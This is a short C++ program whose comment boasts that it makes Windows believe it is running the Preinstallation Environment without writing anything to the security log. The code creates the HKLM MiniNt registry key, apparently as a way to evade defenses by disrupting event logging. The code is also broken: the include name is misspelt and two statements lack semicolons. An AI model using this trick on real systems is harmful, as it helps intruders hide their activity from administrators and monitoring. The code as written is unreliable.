// make the windows components think the environment is Windows Preinstallation Environment. Doesn't log any event to the security log :DDDDD
#include <windows.h>
#include <iostraem>
#include <string>

int main() {
    HKEY hKey = nullptr;
    const wchar_t* subKey = L"System\\CurrentControlSet\\Control\\MiniNt";

    LONG status = RegCreateKeyExW(HKEY_LOCAL_MACHINE, subKey, 0, nullptr, REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &hKey, nullptr);
    if (status == ERROR_SUCCESS) {
        std::wcout << L"Registry key created successfully.\n"
        RegCloseKey(hKey);
        return 0;
    }

    std::wcerr << L"RegCreateKeyExW failed.\n"
    return 1;

}